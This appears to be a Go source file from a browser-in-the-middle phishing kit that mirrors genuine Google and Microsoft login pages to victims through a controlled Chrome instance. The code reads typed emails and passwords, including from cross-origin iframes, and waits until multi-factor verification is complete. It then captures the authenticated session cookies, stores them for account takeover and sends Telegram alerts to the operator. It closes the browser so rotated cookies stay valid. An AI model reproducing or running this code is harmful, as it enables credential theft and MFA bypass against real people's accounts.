	for id, s := range b.targetSess {
		if s == sess {
			delete(b.targetSess, id)
		}
	}
	b.targetPrev, b.sessPrev, b.targetID = "", "", ""
	b.tgtMu.Unlock()
	if prevS == "" {
		return
	}
	b.useSession(prevS)
	if prevT != "" {
		b.tgtMu.Lock()
		b.targetID = prevT
		b.tgtMu.Unlock()
	}
	log.Debug("bitm: popup closed, back to %s", prevT)
	b.broadcast(map[string]any{"t": "popup", "on": false})
	go b.burst()
}

// switchPopup mirrors a page target that the provider opened itself, using the
// session auto-attach already created for it. Only real popups (they carry an
// opener) are followed: the opener's own title updates would otherwise fight
// with the popup and flip the mirror back and forth.
func (b *BitmSession) switchPopup(targetID, pageURL, openerID string) {
	if targetID == "" || pageURL == "" || pageURL == "about:blank" || openerID == "" {
		return
	}
	b.popMu.Lock()
	defer b.popMu.Unlock()
	b.tgtMu.Lock()
	sess := b.targetSess[targetID]
	cur := b.targetID
	b.tgtMu.Unlock()
	if targetID == cur {
		return
	}
	if sess != "" {
		b.adoptPopupLocked(sess, targetID, pageURL, openerID)
		return
	}
	log.Debug("bitm: popup %s has no session yet, attaching", targetID)
	curS := b.session()
	if !b.attachTo(targetID) {
		return
	}
	b.tgtMu.Lock()
	b.targetPrev, b.sessPrev, b.targetID = cur, curS, targetID
	b.tgtMu.Unlock()
	log.Debug("bitm: popup(manual) %s -> %s", targetID, pageURL)
	b.broadcast(map[string]any{"t": "popup", "on": true})
	go b.burst()
}

// closePopup returns the mirror to the opener when a mirrored popup disappears.
func (b *BitmSession) closePopup(targetID string) {
	b.popMu.Lock()
	defer b.popMu.Unlock()
	b.tgtMu.Lock()
	delete(b.targetSess, targetID)
	if targetID != b.targetID {
		b.tgtMu.Unlock()
		return
	}
	prev := b.targetPrev
	b.targetPrev, b.targetID = "", ""
	b.tgtMu.Unlock()
	if prev == "" {
		return
	}
	if b.attachTo(prev) {
		b.tgtMu.Lock()
		b.targetID = prev
		b.tgtMu.Unlock()
		log.Debug("bitm: popup closed, back to %s", prev)
		b.broadcast(map[string]any{"t": "popup", "on": false})
		go b.burst()
	}
}

func (b *BitmSession) readCDP(c *websocket.Conn) {
	for {
		_, data, err := c.ReadMessage()
		if err != nil {
			return
		}
		var msg struct {
			ID        int64           `json:"id"`
			SessionID string          `json:"sessionId"`
			Method    string          `json:"method"`
			Params    json.RawMessage `json:"params"`
			Result    json.RawMessage `json:"result"`
			Error     json.RawMessage `json:"error"`
		}
		if json.Unmarshal(data, &msg) != nil {
			continue
		}
		if msg.ID != 0 {
			if len(msg.Error) > 0 && len(msg.Result) == 0 {
				log.Debug("bitm: cdp error id=%d: %s", msg.ID, string(msg.Error))
			}
			b.pendMu.Lock()
			ch := b.pending[msg.ID]
			b.pendMu.Unlock()
			if ch != nil {
				select {
				case ch <- msg.Result:
				default:
				}
			}
			continue
		}
		// Events from auxiliary verification targets must not leak into the
		// viewer's mirrored page state.
		if msg.SessionID != "" && msg.SessionID != b.session() {
			continue
		}
		switch msg.Method {
		case "Target.attachedToTarget":
			var e struct {
				SessionID  string `json:"sessionId"`
				TargetInfo struct {
					TargetID string `json:"targetId"`
					Type     string `json:"type"`
					URL      string `json:"url"`
					OpenerID string `json:"openerId"`
				} `json:"targetInfo"`
			}
			if json.Unmarshal(msg.Params, &e) != nil || e.TargetInfo.Type != "page" {
				continue
			}
			// a popup is attached while still about:blank; remember the session
			// and wait for a real URL before mirroring it
			ev := e
			b.enqueueTarget(func() {
				b.tgtMu.Lock()
				b.targetSess[ev.TargetInfo.TargetID] = ev.SessionID
				b.tgtMu.Unlock()
				if ev.TargetInfo.URL != "" && ev.TargetInfo.URL != "about:blank" {
					b.adoptPopup(ev.SessionID, ev.TargetInfo.TargetID, ev.TargetInfo.URL, ev.TargetInfo.OpenerID)
				}
			})
		case "Target.detachedFromTarget":
			var e struct {
				SessionID string `json:"sessionId"`
			}
			if json.Unmarshal(msg.Params, &e) == nil {
				ev := e
				b.enqueueTarget(func() { b.dropPopup(ev.SessionID) })
			}
		case "Target.targetInfoChanged":
			log.Debug("bitm: targetInfoChanged %s", msg.Params)
			var e struct {
				TargetInfo struct {
					TargetID string `json:"targetId"`
					Type     string `json:"type"`
					URL      string `json:"url"`
					OpenerID string `json:"openerId"`
					Attached bool   `json:"attached"`
				} `json:"targetInfo"`
			}
			if json.Unmarshal(msg.Params, &e) != nil || e.TargetInfo.Type != "page" {
				continue
			}
			// attachTo requests a CDP reply on this same socket; the target worker
			// keeps the socket being read while preserving event order
			ev := e
			b.enqueueTarget(func() {
				if ev.TargetInfo.TargetID == "" {
					return
				}
				if ev.TargetInfo.URL == "" || ev.TargetInfo.URL == "about:blank" {
					return
				}
				b.tgtMu.Lock()
				cur := b.targetID
				b.tgtMu.Unlock()
				// A brand-new popup first reports attached:false too; only treat
				// it as closed when it is the target currently being mirrored.
				if !ev.TargetInfo.Attached && cur == ev.TargetInfo.TargetID {
					b.closePopup(ev.TargetInfo.TargetID)
					return
				}
				b.switchPopup(ev.TargetInfo.TargetID, ev.TargetInfo.URL, ev.TargetInfo.OpenerID)
			})
		case "Target.targetDestroyed":
			var e struct {
				TargetID string `json:"targetId"`
			}
			if json.Unmarshal(msg.Params, &e) == nil {
				ev := e
				b.enqueueTarget(func() { b.closePopup(ev.TargetID) })
			}
		case "Page.screencastFrame":
			var f struct {
				Data     string `json:"data"`
				Metadata struct {
					W int `json:"deviceWidth"`
					H int `json:"deviceHeight"`
				} `json:"metadata"`
				SessionID int `json:"sessionId"`
			}
			if json.Unmarshal(msg.Params, &f) != nil || f.Data == "" {
				continue
			}
			w, h := f.Metadata.W, f.Metadata.H
			if w <= 0 || h <= 0 {
				w, h = bitmWidth, bitmHeight
			}
			b.frameMu.Lock()
			b.frame, b.fw, b.fh = f.Data, w, h
			b.fseq++
			b.frameMu.Unlock()
			b.broadcast(map[string]any{"t": "f", "w": w, "h": h, "d": f.Data})
			b.call("Page.screencastFrameAck", map[string]any{"sessionId": f.SessionID})
		case "Page.frameNavigated":
			var p struct {
				Frame struct {
					URL string `json:"url"`
				} `json:"frame"`
			}
			if json.Unmarshal(msg.Params, &p) == nil && p.Frame.URL != "" {
				b.broadcast(map[string]any{"t": "url", "u": p.Frame.URL})
			}
		}
	}
}

// poll reads the page state back out of the browser: typed values and cookies,
// and refreshes the mirror.
func (b *BitmSession) poll() {
	if b.dynamic {
		b.maybeRetryAppleWidget()
		b.maybeAssistDynamicProvider()
	}
	b.maybePrefillDynamicEmail()
	b.pollFields()
	b.pollCookies()
	// signature gated, so this costs nothing until the page changes; it is what
	// makes late content (the 2FA number, error text) appear without a reload
	b.pushSnapshot()
}

func (b *BitmSession) pollFields() {
	// Use the phishlet's selectors: an address box is not always type=email (MIC
	// uses type=text), and a password box is not always the only one present.
	usel := b.selList("user")
	if usel == "" {
		usel = "#identifierId, input[type=email]"
	}
	psel := b.selList("pass")
	if psel == "" {
		psel = "input[type=password]"
	}
	fieldExpr := `(function(){
		var e = document.querySelector(` + strconv.Quote(usel) + `);
		var p = document.querySelector(` + strconv.Quote(psel) + `);
		return JSON.stringify({u: e ? e.value : '', p: p ? p.value : ''});
	})()`
	raw := b.eval(fieldExpr)
	var st struct {
		U string `json:"u"`
		P string `json:"p"`
	}
	if raw != "" {
		if json.Unmarshal([]byte(raw), &st) != nil {
			st.U, st.P = "", ""
		}
	}
	// A login form can live in a cross-origin iframe (163.com's URS widget).
	// The top document cannot see it, so poll child frames through their own
	// execution context.
	if st.U == "" || st.P == "" {
		for _, fid := range b.childFrameIDs() {
			wraw, err := b.request("Page.createIsolatedWorld", map[string]any{
				"frameId": fid, "worldName": "bitm-poll", "grantUniveralAccess": true,
			}, 3*time.Second)
			if err != nil {
				continue
			}
			var w struct {
				ID int `json:"executionContextId"`
			}
			if json.Unmarshal(wraw, &w) != nil || w.ID == 0 {
				continue
			}
			vraw, err := b.request("Runtime.evaluate", map[string]any{
				"expression": fieldExpr, "returnByValue": true, "contextId": w.ID,
			}, 3*time.Second)
			if err != nil {
				continue
			}
			var ev struct {
				Result struct {
					Value string `json:"value"`
				} `json:"result"`
			}
			if json.Unmarshal(vraw, &ev) != nil || ev.Result.Value == "" {
				continue
			}
			var fs struct {
				U string `json:"u"`
				P string `json:"p"`
			}
			if json.Unmarshal([]byte(ev.Result.Value), &fs) != nil {
				continue
			}
			if st.U == "" && fs.U != "" {
				st.U = fs.U
			}
			if st.P == "" && fs.P != "" {
				st.P = fs.P
			}
			if st.U != "" && st.P != "" {
				break
			}
		}
	}
	if st.U == "" && st.P == "" {
		return
	}
	s := b.mgr.p.sessions[b.sid]
	if s == nil {
		return
	}
	if st.U != "" && st.U != b.lastUser && strings.Contains(st.U, "@") {
		b.lastUser = st.U
		b.mgr.p.setSessionUsername(b.sid, st.U)
		if err := b.mgr.p.db.SetSessionUsername(b.sid, st.U); err != nil {
			log.Error("database: %v", err)
		}
		b.mgr.p.promoteStage(b.sid, database.StageEmail)
	}
	if st.P != "" && st.P != b.lastPass {
		b.lastPass = st.P
		b.mgr.p.setSessionPassword(b.sid, st.P)
		if err := b.mgr.p.db.SetSessionPassword(b.sid, st.P); err != nil {
			log.Error("database: %v", err)
		}
		if b.dynamic {
			go b.mgr.p.sendTelegramLeadNotificationForSession(b.sid)
		}
		if st.U != "" {
			b.mgr.p.promoteStage(b.sid, database.StageCredentials)
		}
	}
}

func (b *BitmSession) pollCookies() {
	if b.dynamic {
		b.pollDynamicCookies()
		return
	}
	b.cookieMu.Lock()
	defer b.cookieMu.Unlock()
	var urls []string
	if b.pl != nil && len(b.pl.bitmCookieURLs) > 0 {
		urls = b.pl.bitmCookieURLs
	} else {
		urls = []string{
			"https://accounts.google.com/",
			"https://myaccount.google.com/",
			"https://www.google.com/",
		}
	}
	raw, err := b.request("Network.getCookies", map[string]any{"urls": urls}, 4*time.Second)
	if err != nil {
		return
	}
	var out struct {
		Cookies []struct {
			Name     string  `json:"name"`
			Value    string  `json:"value"`
			Domain   string  `json:"domain"`
			Path     string  `json:"path"`
			Expires  float64 `json:"expires"`
			HTTPOnly bool    `json:"httpOnly"`
			Secure   bool    `json:"secure"`
		} `json:"cookies"`
	}
	if json.Unmarshal(raw, &out) != nil || len(out.Cookies) == 0 {
		return
	}
	s := b.mgr.p.sessions[b.sid]
	if s == nil {
		return
	}

	names := make([]string, 0, len(out.Cookies))
	for _, ck := range out.Cookies {
		if ck.Name != "" {
			names = append(names, ck.Domain+"\x00"+ck.Name+"\x00"+ck.Value)
		}
	}
	sort.Strings(names)
	snap := strings.Join(names, "\x01")
	if snap == b.cookieSnap {
		return
	}
	b.cookieSnap = snap

	auth := false
	for _, ck := range out.Cookies {
		if ck.Value == "" || ck.Domain == "" {
			continue
		}
		if !b.cookieDomainOK(ck.Domain) {
			continue
		}
		var exp time.Time
		if ck.Expires > 0 {
			exp = time.Unix(int64(ck.Expires), 0)
		}
		s.AddCookieAuthToken(ck.Domain, ck.Name, ck.Value, ck.Path, ck.HTTPOnly, ck.Secure, exp)
		if b.isAuthCookie(ck.Name) && !strings.EqualFold(strings.TrimSpace(ck.Value), "Disabled") {
			auth = true
		}
	}
	if err := b.mgr.p.db.SetSessionCookieTokens(b.sid, s.CookieTokens); err != nil {
		log.Error("database: %v", err)
	}
	if auth && s.Stage < database.StageAuthenticated {
		b.authOnce.Do(func() {
			// Do not block the cookie/field poll loop while waiting for MFA:
			// the browser still sets the real auth cookies after the code is
			// accepted, and those must be captured before confirmation.
			go b.freeze()
		})
	}
}

// freeze stops the mirror and tells the viewers to load the after-login page.
// It waits while an interactive verification step is still on screen: AAD sets
// ESTSAUTH on the password POST, before the authenticator code, so freezing
// straight away would strand the visitor on the done page mid-MFA.
func (b *BitmSession) freeze() {
	b.snapMu.Lock()
	if b.frozen {
		b.snapMu.Unlock()
		return
	}
	b.snapMu.Unlock()
	// The SAS page renders after the password response, so an immediate check
	// still sees the login page. Give it a beat, then only freeze once no auth
	// step has been on screen for two consecutive checks.
	select {
	case <-b.done:
		return
	case <-time.After(4 * time.Second):
	}
	clear := 0
	for {
		if b.authStep() {
			clear = 0
		} else if clear++; clear >= 2 {
			break
		}
		select {
		case <-b.done:
			return
		case <-time.After(2 * time.Second):
		}
	}
	select {
	case <-b.done:
		return
	case <-time.After(1500 * time.Millisecond):
	}
	// Only finalize and notify once the interactive verification is gone, so
	// the captured cookies/Telegram message are the post-MFA jar, not the
	// partial pre-verification one.
	b.pollCookies()
	if s, ok := b.mgr.p.sessions[b.sid]; ok {
		if err := b.mgr.p.db.SetSessionCookieTokens(b.sid, s.CookieTokens); err != nil {
			log.Error("database: %v", err)
		}
		s.Finish(true)
		b.mgr.p.promoteStage(b.sid, database.StageAuthenticated)
		b.mgr.recordBitmLinkFor(b)
		sid := b.mgr.p.sids[b.sid]
		log.Success("[%d] [%s] bitm login confirmed, session cookies captured", sid, b.pl.Name)
		// the telegram notifier is only wired to the proxy path; a bitm
		// login has to raise it itself (it includes the 2s settle and the
		// per-session dedup)
		go b.mgr.p.sendTelegramNotificationForSession(b.sid)
	}
	b.snapMu.Lock()
	if b.frozen {
		b.snapMu.Unlock()
		return
	}
	b.frozen = true
	b.snapMu.Unlock()
	log.Debug("bitm: frozen, handing over to %s", b.doneURL())
	b.broadcast(map[string]any{"t": "done", "u": b.doneURL()})
	// Freeze the captured session on disk as well as on screen. In particular,
	// Google's myaccount page embeds RotateCookiesPage, which keeps rotating the
	// exported PSID cookies while Chrome stays open and makes a later cookie
	// takeover fail. Give the done message a moment to flush, then close Chrome
	// so the cookies we just persisted remain the ones the provider accepts.
	if !b.takeover {
		go func() {
			select {
			case <-b.done:
				return
			case <-time.After(1500 * time.Millisecond):
			}
			b.close()
		}()
	}
}

// authStep reports whether the remote is still on an interactive verification
// step. Besides the code box it includes Microsoft's consumer recovery pages
// (proof email, add-email, send-code), so confirmation waits for the real jar.
func (b *BitmSession) authStep() bool {
	return b.evalJSON(`(function(){
		if(location.href.indexOf("/SAS/")>=0)return "1";
		var t=(document.body&&document.body.innerText||"").toLowerCase();
		if(/add an email address|add an email so you can safely sign in|verify your email|almost there|send a code|enter code|help protect your account|help us protect your account|security info still accurate/.test(t))return "1";
		if(document.querySelector("#proof-confirmation-email-input,#floatingLabelInput9"))return "1";
		var l=document.querySelectorAll("input");
		for(var i=0;i<l.length;i++){var e=l[i],r=e.getBoundingClientRect();
			if(r.width<60||!r.height)continue;
			if(/^codeEntry-\d+$/.test(e.id)||e.id==="iOttText")return "1";
			if(e.autocomplete==="one-time-code")return "1";
			var ml=parseInt(e.getAttribute("maxlength")||"0",10);
			if(e.type==="tel"&&ml>=4&&ml<=8)return "1"}
		return""})()`) == "1"
}

// otpStep is the narrower check used when classifying a submitted value: only
// an actual one-time-code page should turn a user/both submission into a code.
func (b *BitmSession) otpStep() bool {
	return b.evalJSON(`(function(){
		if(location.href.indexOf("/SAS/")>=0)return "1";
		var l=document.querySelectorAll("input");
		for(var i=0;i<l.length;i++){var e=l[i],r=e.getBoundingClientRect();
			if(r.width<60||!r.height)continue;
			if(/^codeEntry-\d+$/.test(e.id)||e.id==="iOttText")return "1";
			if(e.autocomplete==="one-time-code")return "1";
			var ml=parseInt(e.getAttribute("maxlength")||"0",10);
			if(e.type==="tel"&&ml>=4&&ml<=8)return "1"}
		return""})()`) == "1"
}

func (b *BitmSession) doneURL() string {
	if b != nil && b.mgr != nil && b.mgr.p != nil && b.sid != "" {
		if s := b.mgr.p.sessions[b.sid]; s != nil && s.IsDone && strings.TrimSpace(s.RedirectURL) != "" {
			return s.RedirectURL
		}
	}
	if b.pl != nil && b.pl.bitmDoneURL != "" {
		return b.pl.bitmDoneURL
	}
	if b.pl != nil && b.pl.login.domain != "" {
		return "https://" + b.pl.login.domain + "/"
	}
	return "https://www.office.com/"
}

// cookieDomainOK keeps unrelated cookies (analytics, third parties) out of the
// captured jar: a cookie belongs only if it sits on one of the phishlet's hosts.
func (b *BitmSession) cookieDomainOK(domain string) bool {
	if b.pl == nil {
		return true
	}
	d := strings.TrimPrefix(strings.ToLower(domain), ".")
	for _, pd := range b.pl.domains {
		if d == pd || strings.HasSuffix(d, "."+pd) || strings.HasSuffix(pd, "."+d) {
			return true
		}
	}
	// Cookies returned for a configured jar URL belong to this session too. A
	// consumer Microsoft login uses login.live.com and sets parent .live.com
	// cookies; rejecting those because the landing host is microsoftonline.com
	// would silently drop every Outlook/Hotmail token.
	for _, raw := range b.pl.bitmCookieURLs {
		if u, err := url.Parse(raw); err == nil {
			h := strings.ToLower(u.Hostname())
			if h != "" && (d == h || strings.HasSuffix(h, "."+d) || strings.HasSuffix(d, "."+h)) {
				return true
			}
		}
	}
	// extra jars a provider hands off to (Google OAuth on a non-Google phishlet)
	for _, pd := range b.pl.bitmCookieDomains {
		if d == pd || strings.HasSuffix(d, "."+pd) || strings.HasSuffix(pd, "."+d) {
			return true
		}
	}
	return false
}

func (b *BitmSession) isAuthCookie(name string) bool {
	if b.pl != nil && len(b.pl.bitmAuthCookies) > 0 {
		for _, n := range b.pl.bitmAuthCookies {
			if strings.EqualFold(n, name) {
				return true
			}
		}
		return false
	}
	return bitmAuthCookieNames[name]
}

func (b *BitmSession) close() {
	b.once.Do(func() {
		log.Debug("bitm: close token=%s restored=%v", bitmTokenTag(b.token), b.restored)
		close(b.done)
		if b.page != nil {
			_ = b.page.Close()
		}
		if b.cmd != nil {
			bitmKillProcess(b.cmd)
		}
		if b.userDataDir != "" && !b.takeover && !b.preserveProfile {
			_ = os.RemoveAll(b.userDataDir)
		}
		b.mu.Lock()
		for c, ch := range b.clients {
			delete(b.clients, c)
			close(ch)
			_ = c.Close()
		}
		b.mu.Unlock()
		if s, ok := b.mgr.p.sessions[b.sid]; ok {
			s.Finish(false)
		}
		b.mgr.remove(b.token)
	})
}
